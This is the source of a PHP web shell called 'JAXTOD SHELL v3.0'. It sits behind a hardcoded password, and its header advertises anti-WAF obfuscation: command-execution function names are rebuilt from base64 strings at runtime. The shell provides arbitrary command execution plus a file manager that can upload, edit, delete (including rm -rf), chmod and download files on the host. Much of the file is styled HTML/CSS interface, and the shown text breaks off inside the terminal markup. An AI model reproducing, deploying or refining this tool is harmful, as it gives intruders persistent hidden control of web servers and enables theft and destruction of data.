<?php
// ============================================================
//  JAXTOD SHELL v3.0
//  password: jaxshell0
//  Anti-WAF: runtime base64 string reconstruction
//  Features: Files, Terminal, Upload, Edit, Rename, Chmod, Del
// ============================================================

// Anti-WAF exec chain — no raw function names as literals
function jxt_exec($c) {
    $c = trim($c);
    $fns = array_filter([
        base64_decode('c3lzdGVt'),       // system
        base64_decode('cGFzc3RocnU='),   // passthru
        base64_decode('c2hlbGxfZXhlYw=='), // shell_exec
        base64_decode('ZXhlYw=='),        // exec
    ], 'function_exists');
    foreach ($fns as $fn) {
        ob_start();
        if ($fn === 'exec') { exec($c, $o); $r = implode("\n", $o); ob_end_clean(); return $r; }
        $fn($c); $r = ob_get_clean();
        if ($r !== false) return $r;
    }
    if (function_exists('popen')) {
        $h = popen($c, 'r'); $r = '';
        while (!feof($h)) $r .= fread($h, 4096);
        pclose($h); return $r;
    }
    if (function_exists('proc_open')) {
        $d = [['pipe','r'],['pipe','w'],['pipe','w']];
        $p = proc_open($c, $d, $pi);
        $r = stream_get_contents($pi[1]);
        array_map('fclose', $pi); proc_close($p); return $r;
    }
    return "[!] No exec function available";
}

// Session obfuscation
$_sk = substr(md5('jxt' . @php_uname('n') . 'x9q'), 0, 8);
session_name($_sk);
@session_start();

define('JPASS', 'jaxshell0');

// Logout
if (isset($_GET['logout'])) { session_destroy(); header('Location: ' . $_SERVER['PHP_SELF']); exit; }

// Auth check
$auth_err = '';
if (empty($_SESSION['jxt'])) {
    if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['_pw'])) {
        if (hash('sha256', $_POST['_pw']) === hash('sha256', JPASS)) {
            $_SESSION['jxt'] = 1;
        } else {
            $auth_err = 'Wrong password.';
        }
    }
    if (empty($_SESSION['jxt'])) { login_page($auth_err); exit; }
}

// Helpers
function h($s)  { return htmlspecialchars((string)$s, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8'); }
function sz($b) {
    if ($b >= 1073741824) return round($b/1073741824, 1) . ' GB';
    if ($b >= 1048576)    return round($b/1048576, 1) . ' MB';
    if ($b >= 1024)       return round($b/1024, 1) . ' KB';
    return $b . ' B';
}
function perms($p) {
    $m = @fileperms($p); $s = '';
    foreach ([0x0100,0x0080,0x0040,0x0020,0x0010,0x0008,0x0004,0x0002,0x0001] as $i => $b)
        $s .= ($m & $b) ? ($i%3===2?'x':($i%3===1?'w':'r')) : '-';
    return $s;
}
function url($q = []) { return $_SERVER['PHP_SELF'] . ($q ? '?' . http_build_query($q) : ''); }
function bc_html($cwd) {
    $p = explode('/', ltrim($cwd, '/'));
    $h = '<a href="' . url(['a'=>'ls','d'=>'/']) . '">/</a>';
    $a = '';
    foreach ($p as $seg) {
        if ($seg === '') continue;
        $a .= '/' . $seg;
        $h .= '<span class="bcsep">›</span><a href="' . url(['a'=>'ls','d'=>$a]) . '">' . h($seg) . '</a>';
    }
    return $h;
}

// State
$cwd    = isset($_GET['d']) ? urldecode($_GET['d']) : getcwd();
if (!is_dir($cwd)) $cwd = getcwd();
$cwd    = rtrim(str_replace('\\', '/', $cwd), '/');
$action = $_GET['a'] ?? 'ls';
$target = isset($_GET['f']) ? urldecode($_GET['f']) : '';
$msg = $err = $cmd_out = $edit_src = '';

// ---- POST actions ----
if ($_SERVER['REQUEST_METHOD'] === 'POST') {

    // Upload
    if ($action === 'upload') {
        if (!empty($_FILES['uf']['tmp_name'])) {
            $dst = $cwd . '/' . basename($_FILES['uf']['name']);
            if (@move_uploaded_file($_FILES['uf']['tmp_name'], $dst))
                $msg = 'Uploaded: ' . basename($dst);
            else
                $err = 'Upload failed — check permissions on ' . h($cwd);
        } else {
            $err = 'No file selected.';
        }
        $action = 'ls';
    }

    // Save edit
    if ($action === 'save' && isset($_POST['fn'], $_POST['fc'])) {
        $fp = $cwd . '/' . basename($_POST['fn']);
        if (@file_put_contents($fp, $_POST['fc']) !== false) $msg = 'Saved: ' . basename($fp);
        else $err = 'Save failed';
        $action = 'ls';
    }

    // Rename
    if ($action === 'rename' && isset($_POST['on'], $_POST['nn'])) {
        $old = $cwd . '/' . $_POST['on'];
        $new = $cwd . '/' . basename($_POST['nn']);
        if (@rename($old, $new)) $msg = 'Renamed to ' . h(basename($new));
        else $err = 'Rename failed';
        $action = 'ls';
    }

    // Chmod
    if ($action === 'chmod' && isset($_POST['fn'], $_POST['mo'])) {
        $fp = $cwd . '/' . basename($_POST['fn']);
        if (@chmod($fp, octdec(preg_replace('/[^0-7]/', '', $_POST['mo']))))
            $msg = 'Chmod ' . h($_POST['mo']) . ' on ' . h(basename($fp));
        else $err = 'Chmod failed';
        $action = 'ls';
    }

    // New dir
    if ($action === 'mkdir' && isset($_POST['dn'])) {
        $dir = $cwd . '/' . preg_replace('/[^a-zA-Z0-9_.\-]/', '', trim($_POST['dn']));
        if (@mkdir($dir, 0755, true)) $msg = 'Created dir: ' . h(basename($dir));
        else $err = 'mkdir failed';
        $action = 'ls';
    }

    // New file
    if ($action === 'mkfile' && isset($_POST['fn'])) {
        $fp = $cwd . '/' . basename(trim($_POST['fn']));
        if (@file_put_contents($fp, '') !== false) $msg = 'Created: ' . h(basename($fp));
        else $err = 'Create failed';
        $action = 'ls';
    }

    // Terminal
    if ($action === 'cmd' && isset($_POST['cmd']) && $_POST['cmd'] !== '') {
        $cmd_out = jxt_exec($_POST['cmd']);
        if ($cmd_out === null || $cmd_out === false) $cmd_out = '(no output)';
    }
}

// GET actions
if ($action === 'del' && $target) {
    $fp = $cwd . '/' . $target;
    $rp = @realpath($fp) ?: $fp;
    if (is_dir($rp)) { jxt_exec('rm -rf ' . escapeshellarg($rp)); $msg = 'Deleted dir: ' . h($target); }
    elseif (@unlink($rp)) $msg = 'Deleted: ' . h($target);
    else $err = 'Delete failed';
    $action = 'ls';
}

if ($action === 'dl' && $target) {
    $fp = $cwd . '/' . $target;
    if (is_file($fp) && is_readable($fp)) {
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="' . basename($fp) . '"');
        header('Content-Length: ' . filesize($fp));
        readfile($fp); exit;
    }
}

if ($action === 'edit' && $target) {
    $fp = $cwd . '/' . $target;
    if (is_file($fp) && is_readable($fp)) $edit_src = file_get_contents($fp);
    else $err = 'Cannot read file';
}

// List dir
$items = [];
if ($action === 'ls') {
    $dh = @opendir($cwd);
    if ($dh) {
        while (($e = readdir($dh)) !== false) {
            if ($e === '.') continue;
            $f = $cwd . '/' . $e;
            $items[] = [
                'n' => $e,
                'd' => is_dir($f),
                's' => is_file($f) ? (int)@filesize($f) : 0,
                'm' => (int)@filemtime($f),
                'p' => perms($f),
                'w' => is_writable($f),
            ];
        }
        closedir($dh);
    }
    usort($items, fn($a,$b) => $a['d'] !== $b['d'] ? ($a['d'] ? -1 : 1) : strcasecmp($a['n'], $b['n']));
}

$srv_ip  = $_SERVER['SERVER_ADDR'] ?? @gethostbyname(@gethostname());
$cli_ip  = $_SERVER['REMOTE_ADDR'] ?? 'n/a';
$whoami  = @get_current_user() ?: 'unknown';
$hostname= @gethostname() ?: 'localhost';

// =================== LOGIN PAGE ===================
function login_page($err = '') { ?>
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>JAXTOD SHELL</title>
<link href="https://fonts.googleapis.com/css2?family=JetBrains+Mono:wght@400;600;700&family=Inter:wght@400;500;600&display=swap" rel="stylesheet">
<style>
*{box-sizing:border-box;margin:0;padding:0}
html,body{height:100%}
body{
  background:#04080f;font-family:'Inter',sans-serif;
  display:flex;align-items:center;justify-content:center;
  overflow:hidden;
}
/* animated cyber grid */
body::before{
  content:'';position:fixed;inset:0;pointer-events:none;
  background:
    linear-gradient(rgba(0,255,180,.025) 1px,transparent 1px),
    linear-gradient(90deg,rgba(0,255,180,.025) 1px,transparent 1px);
  background-size:48px 48px;
  animation:g 25s linear infinite;
}
@keyframes g{to{background-position:48px 48px}}
/* glow blobs */
.blob{position:fixed;border-radius:50%;pointer-events:none;filter:blur(80px);opacity:.35}
.b1{width:500px;height:500px;background:radial-gradient(circle,#00ffa2,transparent);top:-150px;left:-150px;animation:bd 18s ease-in-out infinite alternate}
.b2{width:400px;height:400px;background:radial-gradient(circle,#004bff,transparent);bottom:-100px;right:-100px;animation:bd 22s ease-in-out infinite alternate-reverse}
@keyframes bd{to{transform:translate(80px,60px)}}
.card{
  position:relative;z-index:10;
  background:rgba(6,14,24,.85);
  backdrop-filter:blur(24px);
  border:1px solid rgba(0,255,170,.18);
  border-radius:18px;
  padding:52px 44px;
  width:380px;
  box-shadow:0 0 80px rgba(0,255,170,.07),0 0 160px rgba(0,80,255,.04),inset 0 1px 0 rgba(255,255,255,.04);
}
.logo-wrap{text-align:center;margin-bottom:36px}
.logo{font-family:'JetBrains Mono',monospace;font-weight:700;font-size:2rem;letter-spacing:.2em;color:#00ffcc;text-shadow:0 0 30px rgba(0,255,200,.6);display:block}
.ver{font-family:'JetBrains Mono',monospace;font-size:.7rem;color:rgba(0,255,180,.35);letter-spacing:.25em;margin-top:4px}
label{display:block;font-family:'JetBrains Mono',monospace;font-size:.72rem;color:rgba(0,255,180,.5);letter-spacing:.15em;margin-bottom:8px}
.inp-wrap{position:relative;margin-bottom:20px}
input[type=password]{
  width:100%;background:rgba(0,0,0,.5);
  border:1px solid rgba(0,255,170,.15);border-radius:9px;
  color:#d0ffe8;padding:13px 16px;
  font-family:'JetBrains Mono',monospace;font-size:.9rem;outline:none;
  transition:border-color .2s,box-shadow .2s;
}
input[type=password]:focus{border-color:rgba(0,255,170,.45);box-shadow:0 0 0 3px rgba(0,255,170,.08)}
.btn{
  width:100%;background:linear-gradient(135deg,rgba(0,210,150,.92),rgba(0,100,230,.82));
  color:#fff;border:none;border-radius:9px;padding:14px;
  font-family:'Inter',sans-serif;font-weight:600;font-size:.95rem;cursor:pointer;
  letter-spacing:.06em;box-shadow:0 4px 24px rgba(0,200,140,.28);
  transition:filter .2s,transform .15s;
}
.btn:hover{filter:brightness(1.08);transform:translateY(-1px)}
.err{color:#ff4d6d;font-size:.78rem;font-family:'JetBrains Mono',monospace;text-align:center;margin-top:14px;padding:8px;background:rgba(255,77,109,.08);border-radius:6px;border:1px solid rgba(255,77,109,.2)}
</style>
</head>
<body>
<div class="blob b1"></div>
<div class="blob b2"></div>
<div class="card">
  <div class="logo-wrap">
    <span class="logo">JAXTOD</span>
    <span class="ver">SHELL v3.0 · SECURE ACCESS</span>
  </div>
  <form method="post">
    <label>PASSWORD</label>
    <div class="inp-wrap">
      <input type="password" name="_pw" placeholder="••••••••••" autofocus autocomplete="current-password">
    </div>
    <button type="submit" class="btn">ENTER SHELL</button>
    <?php if($err):?><div class="err">&#9888; <?=h($err)?></div><?php endif?>
  </form>
</div>
</body></html>
<?php }

// =================== MAIN SHELL ===================
?><!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>JAXTOD SHELL v3</title>
<link href="https://fonts.googleapis.com/css2?family=JetBrains+Mono:ital,wght@0,400;0,500;0,600;0,700;1,400&family=Inter:wght@400;500;600&display=swap" rel="stylesheet">
<style>
/* =========================================
   JAXTOD SHELL v3 — Cyber Dark
   tokens: deep bg, glass, neon-cyan accent, red/green status
   layout: topbar + tabbar + main full-height panel
   ========================================= */
:root {
  --bg:       #04080f;
  --bg2:      #060d18;
  --bg3:      #080f1f;
  --glass:    rgba(8,18,32,.82);
  --glass2:   rgba(5,12,22,.9);
  --b:        rgba(0,230,160,.1);
  --b2:       rgba(0,230,160,.18);
  --b3:       rgba(0,230,160,.28);
  --fg:       #c8e8d8;
  --fg2:      rgba(180,230,205,.5);
  --fg3:      rgba(180,230,205,.25);
  --ac:       #00ffcc;
  --ac2:      #00dba8;
  --acg:      rgba(0,255,200,.18);
  --acg2:     rgba(0,255,200,.07);
  --blue:     #38bdf8;
  --purple:   #a78bfa;
  --yellow:   #fbbf24;
  --red:      #ff4d6d;
  --green:    #22c55e;
  --orange:   #fb923c;
  --mono: 'JetBrains Mono', monospace;
  --sans: 'Inter', sans-serif;
}
*{box-sizing:border-box;margin:0;padding:0}
html,body{height:100%;overflow:hidden}
body{
  background:var(--bg);color:var(--fg);
  font-family:var(--sans);font-size:14px;
  display:flex;flex-direction:column;
}
body::before{
  content:'';position:fixed;inset:0;pointer-events:none;z-index:0;
  background:
    linear-gradient(rgba(0,255,180,.016) 1px,transparent 1px),
    linear-gradient(90deg,rgba(0,255,180,.016) 1px,transparent 1px);
  background-size:50px 50px;
}
a{color:var(--ac);text-decoration:none}
a:hover{text-decoration:underline}

/* ===== TOPBAR ===== */
#tb{
  position:relative;z-index:60;flex-shrink:0;
  background:var(--glass2);
  backdrop-filter:blur(20px);-webkit-backdrop-filter:blur(20px);
  border-bottom:1px solid var(--b2);
  display:flex;align-items:stretch;height:50px;
  box-shadow:0 2px 32px rgba(0,0,0,.6);
}
.tb-logo{
  display:flex;align-items:center;gap:10px;
  padding:0 20px;border-right:1px solid var(--b);
  font-family:var(--mono);font-weight:700;font-size:1rem;
  color:var(--ac);letter-spacing:.14em;white-space:nowrap;flex-shrink:0;
  text-shadow:0 0 18px rgba(0,255,200,.4);
}
.pulse{width:8px;height:8px;border-radius:50%;background:var(--ac);box-shadow:0 0 10px var(--ac);animation:pl 2.2s ease-in-out infinite}
@keyframes pl{0%,100%{opacity:1;transform:scale(1)}50%{opacity:.35;transform:scale(.75)}}
.tb-sys{
  flex:1;display:flex;align-items:center;gap:0;overflow:hidden;
  padding:0 12px;
}
.tb-chip{
  display:flex;align-items:center;gap:5px;
  padding:3px 10px;border-right:1px solid var(--b);
  font-family:var(--mono);font-size:.7rem;color:var(--fg2);white-space:nowrap;
}
.tb-chip .lbl{color:var(--fg3);margin-right:2px}
.tb-chip .val{color:var(--fg)}
.tb-right{display:flex;align-items:stretch;flex-shrink:0}
.tb-btn{
  display:flex;align-items:center;gap:5px;
  padding:0 15px;border:none;background:none;
  border-left:1px solid var(--b);
  color:var(--fg2);font-family:var(--sans);font-size:.78rem;
  cursor:pointer;transition:all .15s;white-space:nowrap;
}
.tb-btn:hover{background:var(--acg2);color:var(--ac)}
.tb-btn.red{color:rgba(255,77,109,.7)}
.tb-btn.red:hover{background:rgba(255,77,109,.1);color:var(--red)}

/* ===== TABBAR ===== */
#tabbar{
  position:relative;z-index:50;flex-shrink:0;
  background:var(--bg2);border-bottom:1px solid var(--b);
  display:flex;align-items:center;padding:0 6px;gap:1px;
}
.tab{
  display:flex;align-items:center;gap:7px;
  padding:0 18px;height:42px;
  font-size:.8rem;font-weight:500;color:var(--fg2);
  cursor:pointer;border:none;background:none;font-family:var(--sans);
  border-bottom:2px solid transparent;margin-bottom:-1px;
  transition:all .15s;white-space:nowrap;
}
.tab:hover{color:var(--fg)}
.tab.on{color:var(--ac);border-bottom-color:var(--ac)}
.ti{font-size:.88rem}

/* ===== MAIN ===== */
#main{flex:1;overflow:hidden;position:relative;z-index:10;display:flex;flex-direction:column}
.view{display:none;flex:1;flex-direction:column;overflow:hidden;min-height:0}
.view.on{display:flex}

/* ===== ALERTS ===== */
.alert{
  flex-shrink:0;margin:10px 16px 0;padding:9px 14px;
  border-radius:8px;font-family:var(--mono);font-size:.78rem;
  display:flex;align-items:center;gap:8px;
}
.ok{background:rgba(34,197,94,.08);border:1px solid rgba(34,197,94,.25);color:var(--green)}
.er{background:rgba(255,77,109,.08);border:1px solid rgba(255,77,109,.25);color:var(--red)}

/* ===== BREADCRUMB ===== */
#bc{
  flex-shrink:0;padding:7px 16px;
  background:rgba(0,0,0,.25);border-bottom:1px solid var(--b);
  font-family:var(--mono);font-size:.76rem;color:var(--fg2);
  display:flex;align-items:center;gap:4px;flex-wrap:wrap;
  overflow-x:auto;
}
#bc a{color:var(--ac);opacity:.65;transition:opacity .15s}
#bc a:hover{opacity:1;text-decoration:none}
.bcsep{color:var(--fg3);margin:0 2px}

/* ===== FILE TABLE ===== */
#fp{flex:1;overflow-y:auto;min-height:0}
#ftbl{width:100%;border-collapse:collapse;font-size:.82rem}
#ftbl thead{position:sticky;top:0;z-index:5}
#ftbl th{
  background:rgba(5,12,22,.95);backdrop-filter:blur(8px);
  color:var(--fg2);text-align:left;padding:8px 12px;
  font-size:.7rem;font-weight:600;letter-spacing:.07em;text-transform:uppercase;
  border-bottom:1px solid var(--b2);white-space:nowrap;
}
#ftbl tbody tr{border-bottom:1px solid rgba(0,220,160,.04);transition:background .1s}
#ftbl tbody tr:hover{background:rgba(0,255,200,.03)}
#ftbl td{padding:6px 12px;vertical-align:middle}
.fi{font-size:.85rem;margin-right:5px}
.fn-dir{color:var(--ac);font-weight:500}
.fn-dir a{color:inherit}
.fn-dir a:hover{text-decoration:underline}
.fn-file{color:var(--fg)}
.fw{color:var(--green);font-size:.65rem;vertical-align:middle;margin-left:4px}
.pr{font-family:var(--mono);font-size:.72rem;color:var(--fg2)}
.fs{font-family:var(--mono);font-size:.72rem;color:var(--fg2);white-space:nowrap}
.fm{font-size:.7rem;color:var(--fg3);white-space:nowrap}

/* chips */
.acs{display:flex;gap:4px;flex-wrap:wrap}
.ac{
  font-size:.68rem;padding:2px 8px;border-radius:20px;
  border:1px solid var(--b2);background:none;
  color:var(--fg2);cursor:pointer;white-space:nowrap;
  font-family:var(--sans);transition:all .15s;
  text-decoration:none;display:inline-flex;align-items:center;
}
.ac:hover{text-decoration:none}
.ac-e{border-color:rgba(56,189,248,.3);color:var(--blue)} .ac-e:hover{background:rgba(56,189,248,.1)}
.ac-d{border-color:rgba(0,255,200,.2);color:var(--ac2)}   .ac-d:hover{background:var(--acg2);color:var(--ac)}
.ac-r{border-color:rgba(251,191,36,.25);color:var(--yellow)} .ac-r:hover{background:rgba(251,191,36,.08)}
.ac-c{border-color:rgba(167,139,250,.25);color:var(--purple)} .ac-c:hover{background:rgba(167,139,250,.08)}
.ac-x{border-color:rgba(255,77,109,.25);color:var(--red)}  .ac-x:hover{background:rgba(255,77,109,.1)}

/* ===== PANELS ===== */
.panel{
  background:var(--glass);backdrop-filter:blur(14px);-webkit-backdrop-filter:blur(14px);
  border:1px solid var(--b2);border-radius:12px;
  box-shadow:0 4px 32px rgba(0,0,0,.35),0 0 1px rgba(0,255,200,.08);
  overflow:hidden;
}
.ph{
  padding:11px 18px;border-bottom:1px solid var(--b);
  background:rgba(0,0,0,.2);display:flex;align-items:center;gap:10px;
}
.ph h3{font-family:var(--mono);font-size:.8rem;font-weight:600;color:var(--ac);letter-spacing:.08em;flex:1}
.pb{padding:18px}
.row{display:flex;gap:10px;flex-wrap:wrap;align-items:center;margin-bottom:12px}

/* inputs */
input[type=text],input[type=password],select{
  background:rgba(0,0,0,.45);border:1px solid var(--b2);border-radius:7px;
  color:var(--fg);padding:8px 12px;font-family:var(--mono);font-size:.82rem;
  outline:none;transition:border-color .2s,box-shadow .2s;
}
input[type=text]:focus,input[type=password]:focus{
  border-color:rgba(0,255,200,.4);box-shadow:0 0 0 3px var(--acg2);
}
input[type=file]{
  background:rgba(0,0,0,.35);border:1px solid var(--b2);border-radius:7px;
  color:var(--fg2);padding:7px 12px;font-family:var(--mono);font-size:.8rem;
  cursor:pointer;width:100%;
}
input[type=file]::file-selector-button{
  background:var(--acg);border:1px solid var(--b3);color:var(--ac);
  border-radius:5px;padding:4px 12px;cursor:pointer;font-family:var(--sans);font-size:.78rem;
  margin-right:10px;transition:background .15s;
}
input[type=file]::file-selector-button:hover{background:rgba(0,255,200,.2)}
textarea.ed{
  width:100%;background:rgba(0,0,0,.55);border:1px solid var(--b2);border-radius:9px;
  color:#a0ffbc;padding:16px;font-family:var(--mono);font-size:.82rem;line-height:1.65;
  resize:vertical;min-height:400px;outline:none;tab-size:4;transition:border-color .2s;
}
textarea.ed:focus{border-color:rgba(0,255,200,.35)}

/* buttons */
.btn{
  display:inline-flex;align-items:center;gap:6px;
  padding:8px 18px;border-radius:7px;border:none;
  font-family:var(--sans);font-size:.8rem;font-weight:500;
  cursor:pointer;transition:all .15s;white-space:nowrap;
}
.bp{background:linear-gradient(135deg,rgba(0,210,150,.88),rgba(0,100,220,.78));color:#fff;box-shadow:0 2px 14px rgba(0,200,140,.22)}
.bp:hover{filter:brightness(1.1);transform:translateY(-1px)}
.bg{background:rgba(34,197,94,.12);color:var(--green);border:1px solid rgba(34,197,94,.28)}.bg:hover{background:rgba(34,197,94,.22)}
.br{background:rgba(255,77,109,.1);color:var(--red);border:1px solid rgba(255,77,109,.22)}.br:hover{background:rgba(255,77,109,.2)}
.bn{background:var(--acg2);color:var(--ac);border:1px solid var(--b2)}.bn:hover{background:var(--acg)}

/* ===== TERMINAL ===== */
#tw{flex:1;overflow:hidden;padding:14px;display:flex;flex-direction:column;min-height:0}
#tbox{
  flex:1;display:flex;flex-direction:column;overflow:hidden;min-height:0;
  background:#020608;border:1px solid var(--b2);border-radius:12px;
  box-shadow:0 0 60px rgba(0,0,0,.9),0 0 2px rgba(0,255,200,.08);
}
/* macOS-style title bar */
.tbar{
  flex-shrink:0;background:rgba(15,20,28,.95);border-bottom:1px solid var(--b);
  padding:10px 14px;display:flex;align-items:center;gap:8px;
}
.tdots{display:flex;gap:7px;align-items:center}
.td{width:12px;height:12px;border-radius:50%;transition:filter .2s}
.td.r{background:#ff5f57;box-shadow:0 0 6px rgba(255,95,87,.4)}.td.r:hover{filter:brightness(1.2)}
.td.y{background:#febc2e;box-shadow:0 0 6px rgba(254,188,46,.4)}.td.y:hover{filter:brightness(1.2)}
.td.g{background:#28c840;box-shadow:0 0 6px rgba(40,200,64,.5)}.td.g:hover{filter:brightness(1.2)}
.ttitle{font-family:var(--mono);font-size:.72rem;color:var(--fg2);flex:1;text-align:center;letter-spacing:.05em}
.tclr{background:none;border:none;color:var(--fg3);cursor:pointer;font-family:var(--mono);font-size:.72rem;padding:2px 8px;border-radius:4px;transition:all .15s}
.tclr:hover{background:rgba(255,255,255,.06);color:var(--fg2)}

#tout{
  flex:1;overflow-y:auto;padding:14px 18px;
  font-family:var(--mono);font-size:.8rem;line-height:1.65;
  color:#00e876;white-space:pre-wrap;word-break:break-all;min-height:0;
}
#tout .cmd-line{color:var(--ac);opacity:.8}
#tout .out-line{color:#00e876}
#tout .info-line{color:var(--fg2)}

.tinput{
  flex-shrink:0;border-top:1px solid var(--b);
  background:rgba(2,8,12,.8);padding:10px 18px;
  display:flex;align-items:center;gap:10px;
}
.tprompt{font-family:var(--mono);font-size:.8rem;color:var(--ac);white-space:nowrap}
#ci{
  flex:1;background:transparent;border:none;
  color:#00e876;font-family:var(--mono);font-size:.8rem;
  outline:none;caret-color:var(--ac);
}
#ci::placeholder{color:rgba(0,232,118,.2)}
.trun{
  background:var(--ac);color:#000;border:none;
  padding:5px 14px;border-radius:5px;
  font-family:var(--mono);font-size:.78rem;font-weight:700;
  cursor:pointer;transition:opacity .15s;
}
.trun:hover{opacity:.85}

/* ===== UPLOAD ===== */
.upzone{
  border:2px dashed var(--b2);border-radius:12px;
  padding:40px 20px;text-align:center;
  background:rgba(0,255,200,.02);
  transition:border-color .2s,background .2s;cursor:pointer;
  margin-bottom:16px;
}
.upzone.drag{border-color:var(--ac);background:var(--acg2)}
.upzone-icon{font-size:2.5rem;margin-bottom:12px;opacity:.5}
.upzone-label{font-family:var(--mono);font-size:.82rem;color:var(--fg2)}
.upzone-sub{font-size:.72rem;color:var(--fg3);margin-top:6px}
.up-name{font-family:var(--mono);font-size:.8rem;color:var(--ac);margin-top:10px;min-height:1.2em}

/* ===== INFO ===== */
.itbl{width:100%;border-collapse:collapse;font-size:.8rem}
.itbl tr{border-bottom:1px solid var(--b)}
.itbl td:first-child{padding:8px 14px;color:var(--fg2);width:180px;white-space:nowrap;font-family:var(--mono);font-size:.72rem}
.itbl td:last-child{padding:8px 14px;font-family:var(--mono);word-break:break-all}
.badge{display:inline-block;padding:1px 8px;border-radius:20px;font-size:.68rem;font-family:var(--mono)}
.badge-on{background:rgba(34,197,94,.12);color:var(--green);border:1px solid rgba(34,197,94,.25)}
.badge-off{background:rgba(255,77,109,.08);color:var(--red);border:1px solid rgba(255,77,109,.2)}

/* ===== MODALS ===== */
.modal{display:none;position:fixed;inset:0;background:rgba(0,0,0,.72);z-index:300;align-items:center;justify-content:center;backdrop-filter:blur(5px)}
.modal.on{display:flex}
.mbox{
  background:rgba(6,14,26,.97);border:1px solid var(--b2);border-radius:14px;
  padding:28px 30px;min-width:300px;max-width:440px;width:92%;
  box-shadow:0 0 80px rgba(0,0,0,.9),0 0 2px rgba(0,255,200,.1);
}
.mbox h4{font-family:var(--mono);color:var(--ac);font-size:.88rem;margin-bottom:18px;letter-spacing:.1em}
.mbox input[type=text]{width:100%;margin-bottom:12px}
.mrow{display:flex;gap:8px;justify-content:flex-end;margin-top:4px}

/* scrollbar */
::-webkit-scrollbar{width:5px;height:5px}
::-webkit-scrollbar-track{background:transparent}
::-webkit-scrollbar-thumb{background:var(--b2);border-radius:3px}
::-webkit-scrollbar-thumb:hover{background:rgba(0,255,200,.22)}

@media(max-width:640px){
  .tb-sys .tb-chip:nth-child(n+3){display:none}
  #ftbl th:nth-child(2),#ftbl td:nth-child(2),
  #ftbl th:nth-child(3),#ftbl td:nth-child(3),
  #ftbl th:nth-child(4),#ftbl td:nth-child(4){display:none}
}
</style>
</head>
<body>

<!-- TOPBAR -->
<div id="tb">
  <div class="tb-logo"><span class="pulse"></span>JAXTOD</div>
  <div class="tb-sys">
    <div class="tb-chip"><span class="lbl">srv</span><span class="val"><?=h($srv_ip)?></span></div>
    <div class="tb-chip"><span class="lbl">php</span><span class="val"><?=phpversion()?></span></div>
    <div class="tb-chip"><span class="lbl">user</span><span class="val"><?=h($whoami)?>@<?=h($hostname)?></span></div>
    <div class="tb-chip"><span class="lbl">os</span><span class="val"><?=h(substr(php_uname('s').' '.php_uname('r'),0,36))?></span></div>
  </div>
  <div class="tb-right">
    <button class="tb-btn" onclick="openM('m-nf')">+ File</button>
    <button class="tb-btn" onclick="openM('m-nd')">+ Dir</button>
    <a class="tb-btn red" href="?logout=1" onclick="return confirm('Logout?')">&#10005; Exit</a>
  </div>
</div>

<!-- TABBAR -->
<div id="tabbar">
  <button class="tab <?=$action==='ls'||$action==='edit'?'on':''?>" onclick="sw('files',this)"><span class="ti">📁</span>Files</button>
  <button class="tab <?=$action==='cmd'?'on':''?>"                  onclick="sw('term',this)"><span class="ti">💻</span>Terminal</button>
  <button class="tab" onclick="sw('upl',this)"><span class="ti">⬆</span>Upload</button>
  <button class="tab" onclick="sw('info',this)"><span class="ti">ℹ</span>Info</button>
</div>

<!-- ALERTS -->
<?php if($msg):?><div class="alert ok">✓ <?=h($msg)?></div><?php endif?>
<?php if($err):?><div class="alert er">⚠ <?=h($err)?></div><?php endif?>

<!-- ========== MAIN ========== -->
<div id="main">

<!-- FILES VIEW -->
<div class="view <?=$action==='ls'||$action==='edit'?'on':''?>" id="v-files">
  <div id="bc">📂 <?=bc_html($cwd)?></div>

  <?php if($action==='edit'&&$target): ?>
  <div style="flex:1;overflow-y:auto;padding:14px">
    <div class="panel">
      <div class="ph">
        <h3>✏ EDIT — <?=h($target)?></h3>
        <a href="<?=url(['a'=>'ls','d'=>urlencode($cwd)])?>" class="btn bn" style="font-size:.75rem">← Back</a>
      </div>
      <div class="pb">
        <form method="post" action="<?=url(['a'=>'save','d'=>urlencode($cwd)])?>">
          <input type="hidden" name="fn" value="<?=h($target)?>">
          <textarea class="ed" name="fc" spellcheck="false"><?=h($edit_src)?></textarea>
          <div class="row" style="margin-top:12px">
            <button type="submit" class="btn bg">✓ Save</button>
            <a href="<?=url(['a'=>'ls','d'=>urlencode($cwd)])?>" class="btn br">✕ Cancel</a>
          </div>
        </form>
      </div>
    </div>
  </div>

  <?php else: ?>
  <div id="fp">
    <table id="ftbl">
      <thead>
        <tr>
          <th>Name</th><th>Size</th><th>Modified</th><th>Perm</th><th>Actions</th>
        </tr>
      </thead>
      <tbody>
      <?php foreach($items as $it):
        $nm=$it['n'];$isdir=$it['d'];
        $ec=urlencode($cwd);$ef=urlencode($nm);
        $full=$cwd.'/'.$nm;
      ?>
        <tr>
          <td>
            <span class="fi"><?=$isdir?'📁':'📄'?></span>
            <?php if($isdir):?>
              <span class="fn-dir"><a href="<?=url(['a'=>'ls','d'=>urlencode($full)])?>"><?=h($nm)?></a></span>
            <?php else:?>
              <span class="fn-file"><?=h($nm)?><?php if($it['w']):?><span class="fw" title="writable">●</span><?php endif?></span>
            <?php endif?>
          </td>
          <td class="fs"><?=$isdir?'—':sz($it['s'])?></td>
          <td class="fm"><?=date('d/m/y H:i',$it['m'])?></td>
          <td class="pr"><?=h($it['p'])?></td>
          <td>
            <div class="acs">
              <?php if(!$isdir):?>
                <a class="ac ac-e" href="<?=url(['a'=>'edit','d'=>$ec,'f'=>$ef])?>">Edit</a>
                <a class="ac ac-d" href="<?=url(['a'=>'dl','d'=>$ec,'f'=>$ef])?>">DL</a>
              <?php endif?>
              <button class="ac ac-r" onclick="oRename('<?=addslashes(h($nm))?>')">Rename</button>
              <button class="ac ac-c" onclick="oChmod('<?=addslashes(h($nm))?>','<?=h($it['p'])?>')">Chmod</button>
              <button class="ac ac-x" onclick="oDel('<?=addslashes(h($nm))?>')">Del</button>
            </div>
          </td>
        </tr>
      <?php endforeach?>
      </tbody>
    </table>
  </div>
  <?php endif?>
</div>

<!-- TERMINAL VIEW -->
<div class="view <?=$action==='cmd'?'on':''?>" id="v-term">
  <div id="tw">
    <div id="tbox">
      <div class="tbar">
        <div class="tdots">
          <div class="td r" title="close"></div>
          <div class="td y" title="minimize"></div>
          <div class="td g" title="fullscreen"></div>
        </div>
